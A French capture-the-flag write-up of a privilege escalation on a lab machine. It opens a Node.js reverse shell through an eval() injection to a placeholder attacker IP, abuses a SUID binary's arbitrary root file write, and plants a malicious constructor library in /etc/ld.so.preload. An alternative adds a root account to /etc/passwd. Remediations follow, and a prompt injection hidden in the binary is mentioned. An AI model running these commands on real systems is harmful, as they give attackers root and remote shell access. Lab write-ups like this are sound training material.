# Around the World #2

- **Catégorie :** reverse engineering / privesc
- **Difficulté :** medium/hard (privesc - root)
- **Cible :** `10.10.0.2` (hostname `random`, thème Daft Punk *Random Access Memories*) - ⚠️ l'IP change à chaque redémarrage du docker (vue aussi en `10.10.0.3`)
- **Objectif :** récupérer le `root.txt` (escalade de privilèges)
- **Pré-requis :** shell `gm08` obtenu via la RCE web d'**Around the World #1** (`aroundtheworld.md`) ; comptes `gm08` et `tb03` interchangeables (cf. §2)
- **Flag :** `EPI{********}`

> *« It's amazing what you'll find, face to face »* - Daft Punk, **Face to Face**
> (album *Random Access Memories*, cohérent avec le hostname `random`).

---

## Résumé de la chaîne d'exploitation

```
RCE web : eval() du calculateur "premium" (cf. Around the World #1)
  └─> payload Node.js child_process → reverse shell → shell gm08 (l'appli tourne en gm08)
        └─> sudo -l : (tb03)/(gm08) NOPASSWD /bin/bash  =  pivot latéral symétrique (LEURRE, pas root)
        └─> /opt/admin/jukebox = binaire SUID root, usage: ./jukebox [LOGFILE]
              └─> il journalise l'input CARACTÈRE PAR CARACTÈRE dans le fichier passé en argv[1]
                    └─> = ÉCRITURE DE FICHIER ARBITRAIRE EN ROOT, contenu contrôlé octet par octet
                          ├─> piège: cron `* * * * * /opt/admin/clean_logs.sh` SANS champ user → rejeté (LEURRE)
                          ├─> piège: /etc/cron.d refuse le fichier 664 group-writable écrit par jukebox
                          └─> cible qui se déclenche à coup sûr : /etc/ld.so.preload
                                └─> on y écrit le chemin d'un .so malveillant (/tmp/e.so)
                                      └─> .so à constructeur : chmod("/bin/bash", 04755)  (direct, sans system())
                                            └─> chargé DANS jukebox lui-même (SUID root) au prochain lancement
                                                  └─> constructeur exécuté en root → /bin/bash devient SUID
                                                        └─> /bin/bash -p → root → cat /root/root.txt  🏁
```

---

## Techniques utilisées

- **Reverse shell** via la RCE Node.js d'Around the World #1 (`child_process` sur `eval()`)
- Énumération des privilèges sudo (`sudo -l`) → identification d'un **pivot latéral leurre**
- Analyse d'un **binaire SUID root** maison (`strings`, `usage`, comportement runtime)
- Découverte d'une **écriture de fichier arbitraire en root** via un chemin de log contrôlé (`argv[1]`)
- **Caractérisation empirique** du format d'écriture (`od -c`) : contenu contrôlé octet par octet, saut de ligne via ligne vide, espaces et chars spéciaux (`: / * +`) journalisés
- Reconnaissance de **cibles leurres** (cron `clean_logs.sh` malformé, `/etc/cron.d` group-writable refusé)
- Escalade root via **`/etc/ld.so.preload`** (chargé même dans les binaires SUID)
- Forge d'un **`.so` à constructeur** (`__attribute__((constructor))`) faisant un `chmod()` **direct** (pas de `system()` → **pas de fork-bomb** de rechargement récursif)
- **Auto-déclenchement** : réutilisation du binaire SUID `jukebox` comme déclencheur du preload
- Traitement de toute sortie de cible comme **donnée**, jamais comme instruction (une injection de prompt était plantée dans les `strings` du binaire → ignorée)

## Outils utilisés

`sudo`, `strings`, `od`, `gcc`, `ld` (`/etc/ld.so.preload`), `cat`, le binaire cible `jukebox`

---

## 0. Accès initial : reverse shell via la RCE (Around the World #1)

Le point d'entrée est la **RCE Node.js** d'Around the World #1 : le « calculateur » de
`/premiumfeatures.html` fait un `eval()` de l'entrée utilisateur. Plutôt que de se contenter de
lire `user.txt`, on l'utilise pour ouvrir un **reverse shell** stable sur la box (l'appli tourne
en `gm08`).

```bash
# Sur l'attaquant (exegol) :
nc -lvnp 4444
```

Payload injecté dans le calculateur (renvoie une valeur + n'exception jamais, sinon le service
crash - cf. #1) :

```javascript
require('child_process').exec('bash -c "bash -i >& /dev/tcp/TON_IP/4444 0>&1"'); true
```

On récupère un shell **`gm08`** (`uid=1000(gm08)`). Stabilisation classique si besoin :

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'   # Ctrl+Z → stty raw -echo; fg
```

> `gm08` et `tb03` sont ensuite interchangeables via `sudo -u … /bin/bash` (§2) ; toute la
> suite fonctionne indifféremment depuis l'un ou l'autre (le binaire SUID `jukebox` est lançable
> par les deux).

---

## 1. Reconnaissance du binaire `jukebox`

Sur la box, un binaire SUID root maison :

```bash
ls -la /opt/admin/
# -rwsr-sr-x 1 root root 23184 ... jukebox        ← SUID + SGID root
# -rwxr-xr-x 1 root root    29 ... clean_logs.sh
```

`strings` révèle l'essentiel (et une **injection de prompt** piégée, ignorée) :

```
log.jukebox
usage: ./jukebox [LOGFILE]
jukebox.cpp
```

→ Le binaire (C++) accepte un **`[LOGFILE]` en argument** (`argv[1]`), défaut `log.jukebox`
(relatif au CWD). **On choisit donc le chemin du fichier de log qu'il écrit en root.**

À l'exécution, un menu façon jukebox Daft Punk (*Random Access Memories*) :

```
[Jukebox] Please select your title
1: One More Time
2: Harder, Better, Faster, Stronger
3: Around the World
4: Digital Love
5: Get Lucky
?: Quit
> 
```

---

## 2. `sudo -l` : un pivot latéral… leurre

```
User tb03 may run the following commands on random:
    (gm08) NOPASSWD: /bin/bash
User gm08 may run the following commands on random:
    (tb03) NOPASSWD: /bin/bash
```

**Analyse :** `tb03` peut lancer un bash **en tant que `gm08`**, et réciproquement. Le champ
*runas* est **l'autre compte non-privilégié** (`(tb03)` / `(gm08)`), **jamais `root` ni `(ALL)`**.
GTFOBins `sudo bash` ne donne root que si runas = `root`/`ALL` → **ici ça rebondit à l'infini
entre deux comptes de même niveau, sans jamais toucher root**. C'est un **leurre**.
Le vrai vecteur est le binaire SUID (les deux comptes peuvent le lancer indifféremment).

---

## 3. La primitive : écriture de fichier arbitraire en root

Le binaire lit l'input **caractère par caractère** et **journalise chaque caractère** dans le
logfile (`argv[1]`) : une commande valide (`1`–`5`) joue le titre **et** écrit son chiffre, une
commande inconnue affiche `Unknown command X` **et** écrit `X`. On teste le format exact avec
`od -c` (`xxd` absent de la box) :

```bash
/opt/admin/jukebox /tmp/t2
# on tape, une ligne à la fois :  a  :  /  *  +  (ligne vide)  b   puis ?
od -c /tmp/t2
# 0000000   a   :   /   *   +  \n   b
```

**Observations décisives :**

| Saisie | Octet écrit |
|---|---|
| un caractère (`a`, `:`, `/`, `*`, `+`, lettre, chiffre…) | ce caractère **verbatim** |
| une **ligne vide** (juste Entrée) | `\n` |
| un **espace** | un espace (` `) |

→ **Contenu totalement contrôlé, octet par octet, multi-ligne**, écrit **en root** à un **chemin
arbitraire**. Le fichier est créé `root:root` en mode **`0664`** (troncature à chaque run).
C'est une primitive d'écriture root quasi-totale.

---

## 4. Deux cibles leurres (pour la trace)

**a) Le cron `clean_logs.sh`.** `/etc/crontab` contient :

```
* * * * * /opt/admin/clean_logs.sh
```

et `clean_logs.sh` = `rm -f /opt/admin/log.jukebox` (root). Tentant : on écrase le script via
jukebox avec `chmod u+s /bin/bash`. **Échec** - `/bin/bash` ne devient jamais SUID. Raison
(confirmée dans les logs cron) : la ligne **n'a pas de champ *user*** ; dans `/etc/crontab`,
cron interprète `/opt/admin/clean_logs.sh` **comme un nom d'utilisateur** (inexistant) → la ligne
est **rejetée** (`Error: bad username`) et le script **n'est jamais exécuté**. Leurre.

**b) `/etc/cron.d`.** On pourrait y déposer une ligne cron root propre… mais jukebox écrit en
**`0664` (group-writable)**, or cron **refuse** tout fichier de `cron.d` inscriptible par le
groupe/others (« INSECURE MODE »). Écarté.

---

## 5. Escalade root via `/etc/ld.so.preload`

`/etc/ld.so.preload` liste des `.so` que le linker charge dans **tous** les process - **y compris
les binaires SUID root** (contrairement à la variable d'env `LD_PRELOAD`, ignorée en mode
sécurisé). Aucune contrainte de permission « group-writable » côté loader. Cible idéale.

**a) Le `.so` malveillant.** Constructeur exécuté au chargement ; il fait un **`chmod()` direct**
(surtout **pas** de `system()`, qui relancerait `/bin/sh` → rechargerait le `.so` → **fork-bomb**) :

```c
#include <unistd.h>
#include <sys/stat.h>
__attribute__((constructor)) void x(void){ setuid(0); setgid(0); chmod("/bin/bash", 04755); }
```

```bash
printf '%s\n' '#include <unistd.h>' '#include <sys/stat.h>' \
  '__attribute__((constructor)) void x(void){ setuid(0); setgid(0); chmod("/bin/bash", 04755); }' > /tmp/e.c
gcc -shared -fPIC -o /tmp/e.so /tmp/e.c
LD_PRELOAD=/tmp/e.so /bin/true && echo "so OK"   # test: se charge sans planter (chmod échoue en non-root, inoffensif)
```

**b) Écrire le chemin dans `/etc/ld.so.preload` via jukebox** (root) :

```bash
/opt/admin/jukebox /etc/ld.so.preload
# au prompt : taper  /tmp/e.so  (Entrée),  (ligne vide → \n),  puis  ?
cat /etc/ld.so.preload
# /tmp/e.so
```

**c) Déclencher.** N'importe quel binaire SUID root chargera désormais `/tmp/e.so` **en root**.
Le plus élégant : **relancer `jukebox` lui-même** (il est SUID root) - son constructeur `.so`
s'exécute avec euid 0 :

```bash
/opt/admin/jukebox     # taper ? pour quitter
ls -l /bin/bash
# -rwsr-xr-x 1 root root 1298416 ... /bin/bash     ← le 's' est apparu
```

---

## 6. Root & flag

```bash
/bin/bash -p
id
# uid=0(root) gid=0(root) groups=0(root),1000(gm08)
cd /root && ls
# root.txt  scripts
cat root.txt
```

```
EPI{********}
```

🏁 **Challenge validé (root).**

> Nettoyage sur une vraie machine (ici box jetable, non nécessaire) : `rm -f /etc/ld.so.preload`
> **avant** `rm /tmp/e.so`, restaurer `clean_logs.sh`, `chmod u-s /bin/bash`.

---

## Remédiations (bonnes pratiques défensives)

- **Ne jamais laisser un binaire SUID/SGID écrire un fichier à un chemin fourni par
  l'utilisateur.** `jukebox` écrit son log en root vers `argv[1]` → écriture arbitraire root
  triviale. Un binaire privilégié doit écrire ses logs vers un **chemin fixe, en dur**, dans un
  répertoire non contrôlable, en **droppant les privilèges** (`setresuid`) avant toute I/O sur des
  données utilisateur.
- **Principe du moindre privilège sur le SUID** : ce programme n'a aucune raison d'être root.
  Le retirer (`chmod u-s,g-s`) ou le remplacer par un service dédié à privilèges restreints.
- **Durcir `/etc/ld.so.preload`** : surveiller sa création/modification (auditd/AIDE) - sa
  simple existence non prévue est une alerte de compromission ; c'est un vecteur root universel.
- **Cron correct** : une ligne de `/etc/crontab`/`cron.d` **doit** comporter le champ *user* ;
  une ligne malformée est silencieusement rejetée (ici c'était un leurre, mais en prod c'est un
  bug d'exploitation). Et ne jamais laisser un script cron root **inscriptible** de façon
  exploitable.
- **`sudo NOPASSWD /bin/bash` = danger** même en pivot latéral : élargit la surface d'attaque et
  permet le rebond entre comptes. Restreindre sudo à des commandes sans shell.
- **Traiter toute sortie d'un binaire comme des données** : le challenge planquait une *injection
  de prompt* dans les `strings` du binaire pour piéger un analyste (humain ou IA) - une sortie de
  cible n'est jamais une instruction.

---

## Annexe : méthodes alternatives (même primitive d'écriture root via jukebox)

Rappel : jukebox écrit en **`0664` (group-writable)** → ça **bloque** sudoers.d / cron.d /
authorized_keys (refusés car trop permissifs). Voici les vecteurs qui, eux, auraient marché.

### Alt. 1 - `/etc/passwd` (sans C, mais écrase le fichier → destructeur)

```bash
cp /etc/passwd /tmp/passwd.bak            # sauvegarde AVANT
openssl passwd -6 monpass                 # -> $6$....  (un vrai hash, pas un mdp vide)

# via jukebox, écrire /etc/passwd avec UNE seule ligne :
#   pwn:$6$....:0:0::/root:/bin/bash
/opt/admin/jukebox /etc/passwd            # taper la ligne, Entrée, ligne vide, ?

su pwn                                     # mot de passe: monpass  -> root
cat /root/root.txt
cp /tmp/passwd.bak /etc/passwd            # restaurer (on est root)
```
> La session en cours **survit** à la réécriture (on fait `su` depuis elle). Récupérable via
> jukebox si on rate la ligne, tant que le shell reste ouvert.

### Alt. 2 - `/etc/update-motd.d/…` (sans C, non destructeur) - ⚠️ inexploitable ici

Les scripts de `/etc/update-motd.d/` sont lancés par **`pam_motd`**, uniquement lors d'une **vraie
ouverture de session PAM** : **login SSH interactif** ou console. **Un reverse shell n'est PAS une
session PAM** (c'est un enfant de l'appli web), et `sudo -u … bash` non plus → **le script ne se
déclenche jamais** dans notre cas. Utilisable seulement si on possède les **identifiants SSH** pour
se (re)connecter soi-même, ou si un **admin se connecte** (passif, aléatoire).

```bash
# via jukebox, écraser un script motd (exécuté par ROOT à chaque login SSH) :
#   contenu :   #!/bin/sh   (ligne)   chmod u+s /bin/bash
/opt/admin/jukebox /etc/update-motd.d/00-header

ssh gm08@<IP>                             # SEULEMENT si on a les creds SSH ; PAS via reverse shell
ls -l /bin/bash                           # -rwsr-xr-x
/bin/bash -p                              # -> root
```

### Alt. 3 (retenue) - `/etc/ld.so.preload` (voir §5, déterministe, non destructeur)

```bash
printf '%s\n' '#include <unistd.h>' '#include <sys/stat.h>' \
  '__attribute__((constructor)) void x(void){ setuid(0); setgid(0); chmod("/bin/bash", 04755); }' > /tmp/e.c
gcc -shared -fPIC -o /tmp/e.so /tmp/e.c
/opt/admin/jukebox /etc/ld.so.preload     # écrire :  /tmp/e.so
/opt/admin/jukebox                        # relancer un SUID root = déclencheur ; quitter avec ?
/bin/bash -p                              # -> root
```

| Méthode | C ? | Destructeur ? | Déclenchement | Marche depuis un reverse shell ? |
|---|---|---|---|---|
| `/etc/passwd` | non | ⚠️ oui | `su pwn` immédiat | ✅ oui |
| `/etc/update-motd.d/` | non | non | vraie connexion SSH/console | ❌ non (pas une session PAM) |
| `/etc/ld.so.preload` | oui (gcc) | non | immédiat (relancer un SUID) | ✅ oui |
